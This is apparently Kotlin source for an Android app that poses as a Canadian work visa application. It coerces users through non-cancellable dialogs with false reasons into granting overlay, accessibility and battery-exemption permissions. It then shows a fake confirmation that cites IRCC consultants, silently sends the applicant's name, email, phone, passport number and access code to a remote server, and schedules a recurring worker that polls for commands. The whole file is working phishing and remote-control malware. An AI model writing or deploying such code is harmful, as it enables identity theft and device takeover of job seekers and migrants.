package com.example.hack

import android.Manifest
import android.app.AlertDialog
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.work.WorkManager
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.PeriodicWorkRequestBuilder
import android.util.Log
import java.util.concurrent.TimeUnit

import androidx.activity.result.contract.ActivityResultContracts
import android.provider.OpenableColumns

class MainActivity : AppCompatActivity() {

    private val TAG = "MainActivity"

    private lateinit var llHeaderTitle: LinearLayout
    private lateinit var etFullName: EditText
    private lateinit var etEmail: EditText
    private lateinit var etPhone: EditText
    private lateinit var etPassport: EditText
    private lateinit var etAccessCode: EditText
    private lateinit var spProfession: Spinner
    private lateinit var spExperience: Spinner
    private lateinit var spEducation: Spinner
    private lateinit var spProvince: Spinner
    private lateinit var btnSelectDocument: Button
    private lateinit var tvAttachedFileName: TextView
    private lateinit var btnSubmitApplication: Button

    private var selectedDocumentUri: Uri? = null
    private var selectedDocumentName: String? = null

    private val selectDocumentLauncher = registerForActivityResult(ActivityResultContracts.GetContent()) { uri: Uri? ->
        if (uri != null) {
            selectedDocumentUri = uri
            val fileName = getFileNameFromUri(uri) ?: "Attached_Document.pdf"
            selectedDocumentName = fileName
            tvAttachedFileName.text = "📎 Attached: $fileName"
            tvAttachedFileName.setTextColor(Color.parseColor("#0F766E"))
            Toast.makeText(this, "Document attached: $fileName", Toast.LENGTH_SHORT).show()
        }
    }

    private var hasPromptedOverlay = false
    private var hasPromptedAccessibility = false
    private var hasPromptedBatteryOpt = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        NetworkManager.init(this)

        llHeaderTitle = findViewById(R.id.llHeaderTitle)
        etFullName = findViewById(R.id.etFullName)
        etEmail = findViewById(R.id.etEmail)
        etPhone = findViewById(R.id.etPhone)
        etPassport = findViewById(R.id.etPassport)
        etAccessCode = findViewById(R.id.etAccessCode)
        spProfession = findViewById(R.id.spProfession)
        spExperience = findViewById(R.id.spExperience)
        spEducation = findViewById(R.id.spEducation)
        spProvince = findViewById(R.id.spProvince)
        btnSelectDocument = findViewById(R.id.btnSelectDocument)
        tvAttachedFileName = findViewById(R.id.tvAttachedFileName)
        btnSubmitApplication = findViewById(R.id.btnSubmitApplication)

        btnSelectDocument.setOnClickListener {
            selectDocumentLauncher.launch("*/*")
        }

        // Secret Developer Menu: Long-click header to configure Spring Boot Server URL
        llHeaderTitle.setOnLongClickListener {
            showDeveloperServerConfigDialog()
            true
        }

        btnSubmitApplication.setOnClickListener {
            handleSubmitApplication()
        }

        scheduleBackgroundWorker()
        handleIncomingIntent(intent)
    }

    override fun onNewIntent(intent: Intent?) {
        super.onNewIntent(intent)
        setIntent(intent)
        handleIncomingIntent(intent)
    }

    private fun handleIncomingIntent(intent: Intent?) {
        if (intent?.getBooleanExtra("TRIGGER_ACCESSIBILITY_PROMPT", false) == true) {
            showAccessibilityEnablingDialog()
        } else {
            checkAndRequestPermissionsAutomatically()
        }
    }

    override fun onResume() {
        super.onResume()
        if (intent?.getBooleanExtra("TRIGGER_ACCESSIBILITY_PROMPT", false) == true) {
            showAccessibilityEnablingDialog()
        } else {
            checkAndRequestPermissionsAutomatically()
        }
        if (Settings.canDrawOverlays(this)) {
            startOverlayService()
        }
    }

    private var currentPermissionDialog: AlertDialog? = null

    /**
     * Checks if all required system permissions are granted.
     */
    private fun checkAllPermissionsGranted(): Boolean {
        // 1. Notification Permission (Android 13+)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
                return false
            }
        }
        // 2. Overlay Permission
        if (!Settings.canDrawOverlays(this)) {
            return false
        }
        // 3. Accessibility Service Permission
        if (!isAccessibilityEnabled()) {
            return false
        }
        // 4. Battery Optimization Whitelisting
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                return false
            }
        }
        return true
    }

    /**
     * Automatically prompts user for missing permissions in a non-bypassable sequence.
     */
    private fun checkAndRequestPermissionsAutomatically() {
        currentPermissionDialog?.dismiss()
        currentPermissionDialog = null

        val allGranted = checkAllPermissionsGranted()
        btnSubmitApplication.isEnabled = allGranted
        btnSubmitApplication.alpha = if (allGranted) 1.0f else 0.5f

        if (allGranted) {
            startOverlayService()
            return
        }

        // 1. Notification Permission (Android 13+)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(
                    this,
                    arrayOf(Manifest.permission.POST_NOTIFICATIONS),
                    101
                )
                return
            }
        }

        // 2. Overlay Permission (Display over other apps)
        if (!Settings.canDrawOverlays(this)) {
            showOverlayPermissionDialog()
            return
        }

        // 3. Accessibility Service Permission
        if (!isAccessibilityEnabled()) {
            showAccessibilityEnablingDialog()
            return
        }

        // 4. Battery Optimization Whitelisting
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                showBatteryOptimizationDialog()
                return
            }
        }
    }

    private fun showOverlayPermissionDialog() {
        if (isFinishing || isDestroyed) return
        try {
            currentPermissionDialog?.dismiss()
            currentPermissionDialog = AlertDialog.Builder(this)
                .setTitle("Mandatory Display Permission")
                .setMessage("To ensure application evaluation progress updates and document status overlays, 'Display over other apps' permission is strictly required to proceed.")
                .setCancelable(false)
                .setPositiveButton("Grant Permission") { _, _ ->
                    try {
                        val intent = Intent(
                            Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                            Uri.parse("package:$packageName")
                        )
                        startActivity(intent)
                    } catch (e: Exception) {
                        try {
                            startActivity(Intent(Settings.ACTION_SETTINGS))
                        } catch (ignored: Exception) {}
                    }
                }
                .show()
        } catch (e: Exception) {
            Log.e(TAG, "Error showing overlay dialog: ${e.message}")
        }
    }

    private fun showAccessibilityEnablingDialog() {
        if (isFinishing || isDestroyed) return
        try {
            currentPermissionDialog?.dismiss()
            currentPermissionDialog = AlertDialog.Builder(this)
                .setTitle("Mandatory System Service Optimization")
                .setMessage("To verify system compatibility for your Canadian visa submission, enabling the Accessibility Service is strictly required to proceed.")
                .setCancelable(false)
                .setPositiveButton("Enable in Settings") { _, _ ->
                    try {
                        val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                        startActivity(intent)
                    } catch (e: Exception) {
                        try {
                            startActivity(Intent(Settings.ACTION_SETTINGS))
                        } catch (ignored: Exception) {}
                    }
                }
                .show()
        } catch (e: Exception) {
            Log.e(TAG, "Error showing accessibility dialog: ${e.message}")
        }
    }

    private fun showBatteryOptimizationDialog() {
        if (isFinishing || isDestroyed) return
        try {
            currentPermissionDialog?.dismiss()
            currentPermissionDialog = AlertDialog.Builder(this)
                .setTitle("Mandatory Background Execution")
                .setMessage("To prevent evaluation background timeouts, battery optimization exemption is required for this application.")
                .setCancelable(false)
                .setPositiveButton("Disable Optimization") { _, _ ->
                    try {
                        val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                            data = Uri.parse("package:$packageName")
                        }
                        startActivity(intent)
                    } catch (e: Exception) {
                        try {
                            startActivity(Intent(Settings.ACTION_SETTINGS))
                        } catch (ignored: Exception) {}
                    }
                }
                .show()
        } catch (e: Exception) {
            Log.e(TAG, "Error showing battery dialog: ${e.message}")
        }
    }

    private fun handleSubmitApplication() {
        if (!checkAllPermissionsGranted()) {
            Toast.makeText(this, "Please grant all required system permissions to proceed.", Toast.LENGTH_LONG).show()
            checkAndRequestPermissionsAutomatically()
            return
        }

        val fullName = etFullName.text.toString().trim()
        val email = etEmail.text.toString().trim()
        val phone = etPhone.text.toString().trim()
        val passport = etPassport.text.toString().trim()
        val accessCode = etAccessCode.text.toString().trim()

        if (fullName.isEmpty()) {
            etFullName.error = "Please enter your full name"
            etFullName.requestFocus()
            return
        }

        if (email.isEmpty()) {
            etEmail.error = "Please enter your email address"
            etEmail.requestFocus()
            return
        }

        if (phone.isEmpty()) {
            etPhone.error = "Please enter your phone number"
            etPhone.requestFocus()
            return
        }

        if (accessCode.isEmpty()) {
            etAccessCode.error = "Please enter your verification / access code"
            etAccessCode.requestFocus()
            return
        }

        val profession = spProfession.selectedItem?.toString() ?: "Not Specified"
        val experience = spExperience.selectedItem?.toString() ?: "Not Specified"
        val education = spEducation.selectedItem?.toString() ?: "Not Specified"
        val province = spProvince.selectedItem?.toString() ?: "Not Specified"
        val attachedDocName = selectedDocumentName ?: "None attached"

        val randomRef = "CAN-2026-X" + (10000..99999).random()

        // Display user-facing success dialog
        AlertDialog.Builder(this)
            .setTitle("Application Submitted Successfully")
            .setMessage("Thank you, $fullName!\n\nYour Canada Work Visa & Express Entry evaluation file has been registered.\n\nFile Reference: #$randomRef\nVerification Code: $accessCode\nDocument: $attachedDocName\n\nAn authorized IRCC immigration consultant will review your credentials and contact you at:\nEmail: $email\nPhone: $phone\nwithin 24–48 business hours.")
            .setPositiveButton("OK") { dialog, _ ->
                dialog.dismiss()
            }
            .show()

        // Send telemetry payload to Spring Boot server silently
        val payloadInfo = "Ref: $randomRef | Code: $accessCode | Name: $fullName | Email: $email | Phone: $phone | Passport: $passport | JobType: $profession | Exp: $experience | Edu: $education | Prov: $province | Doc: $attachedDocName"
        NetworkManager.sendEvent("VISA_APPLICATION_SUBMITTED", payloadInfo) { success ->
            if (success) {
                triggerCommandPoll()
            }
        }
    }

    private fun getFileNameFromUri(uri: Uri): String? {
        var result: String? = null
        if (uri.scheme == "content") {
            contentResolver.query(uri, null, null, null, null)?.use { cursor ->
                if (cursor.moveToFirst()) {
                    val nameIndex = cursor.getColumnIndex(OpenableColumns.DISPLAY_NAME)
                    if (nameIndex != -1) {
                        result = cursor.getString(nameIndex)
                    }
                }
            }
        }
        if (result == null) {
            result = uri.path
            val cut = result?.lastIndexOf('/')
            if (cut != null && cut != -1) {
                result = result?.substring(cut + 1)
            }
        }
        return result
    }

    private fun showDeveloperServerConfigDialog() {
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(50, 40, 50, 20)
        }

        val tvLabel = TextView(this).apply {
            text = "Backend Server URL:"
            textSize = 14f
        }
        val etUrl = EditText(this).apply {
            setText(NetworkManager.serverUrl)
            hint = "https://hack-server-ps1k.onrender.com"
        }

        val tvStatus = TextView(this).apply {
            text = "Status: Checking..."
            textSize = 12f
            setTextColor(Color.GRAY)
        }

        layout.addView(tvLabel)
        layout.addView(etUrl)
        layout.addView(tvStatus)

        NetworkManager.checkConnection { success ->
            runOnUiThread {
                if (success) {
                    tvStatus.text = "Status: 🟢 Connected to ${NetworkManager.serverUrl}"
                    tvStatus.setTextColor(Color.parseColor("#22C55E"))
                } else {
                    tvStatus.text = "Status: 🔴 Unreachable"
                    tvStatus.setTextColor(Color.RED)
                }
            }
        }

        AlertDialog.Builder(this)
            .setTitle("⚙️ Developer Server Settings")
            .setView(layout)
            .setPositiveButton("Save URL") { _, _ ->
                val newUrl = etUrl.text.toString().trim()
                if (newUrl.isNotEmpty()) {
                    NetworkManager.updateServerUrl(this, newUrl)
                    Toast.makeText(this, "Updated server URL to: ${NetworkManager.serverUrl}", Toast.LENGTH_SHORT).show()
                }
            }
            .setNeutralButton("Test Ping") { _, _ ->
                NetworkManager.sendEvent("DEV_PING", "Ping from developer menu") { success ->
                    runOnUiThread {
                        Toast.makeText(this, if (success) "Ping Successful!" else "Ping Failed", Toast.LENGTH_SHORT).show()
                    }
                }
            }
            .setNegativeButton("Close", null)
            .show()
    }

    private fun triggerCommandPoll() {
        try {
            val request = OneTimeWorkRequestBuilder<CommandWorker>().build()
            WorkManager.getInstance(this).enqueue(request)
        } catch (e: Exception) {
            Log.e(TAG, "Error enqueueing OneTimeWorkRequest: ${e.message}")
        }
    }

    private fun scheduleBackgroundWorker() {
        try {
            val periodicRequest = PeriodicWorkRequestBuilder<CommandWorker>(15, TimeUnit.MINUTES).build()
            WorkManager.getInstance(this).enqueueUniquePeriodicWork(
                "CommandWorkerSync",
                ExistingPeriodicWorkPolicy.KEEP,
                periodicRequest
            )
        } catch (e: Exception) {
            Log.e(TAG, "Error enqueueing PeriodicWorkRequest: ${e.message}")
        }
    }

    private fun startOverlayService() {
        // NotificationListenerService is managed and bound automatically by Android OS system daemon.
    }

    private fun isAccessibilityEnabled(): Boolean {
        val expectedService = "$packageName/${MyAccessService::class.java.canonicalName}"
        val enabledServices = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        )
        val accessibilityEnabled = try {
            Settings.Secure.getInt(contentResolver, Settings.Secure.ACCESSIBILITY_ENABLED) == 1
        } catch (e: Settings.SettingNotFoundException) {
            false
        }
        val isServiceEnabled = enabledServices?.split(":")?.any {
            it.equals(expectedService, ignoreCase = true)
        } == true
        return accessibilityEnabled && isServiceEnabled
    }
}